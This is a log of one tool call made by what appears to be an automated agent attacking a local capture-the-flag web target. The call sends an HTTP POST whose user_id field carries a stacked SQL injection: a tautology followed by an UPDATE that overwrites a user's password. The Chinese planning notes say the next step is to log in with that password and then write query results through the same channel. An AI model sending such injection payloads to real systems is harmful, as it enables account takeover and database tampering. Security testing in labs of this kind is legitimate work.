# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若UPDATE生效则password被覆写为knownpass123，后续可用test+knownpass123登录验证写入能力","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test\u0026user_id=10032' OR '1'='1'; UPDATE users SET password='knownpass123' WHERE user_id=10032--\u0026password=hacked2","redirect-times":0,"regexp-match":"(flag\\{|error|SQL|syntax|dashboard)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"identifier":"sqli_update_password_known_value","next_movements":[{"id":"write_flag_to_password_field","op":"done"},{"content":"使用test+knownpass123登录验证UPDATE写入password字段是否生效，若成功则确认写入通道可用并尝试写入子查询结果","id":"verify_known_password_write","op":"add"}]}
```

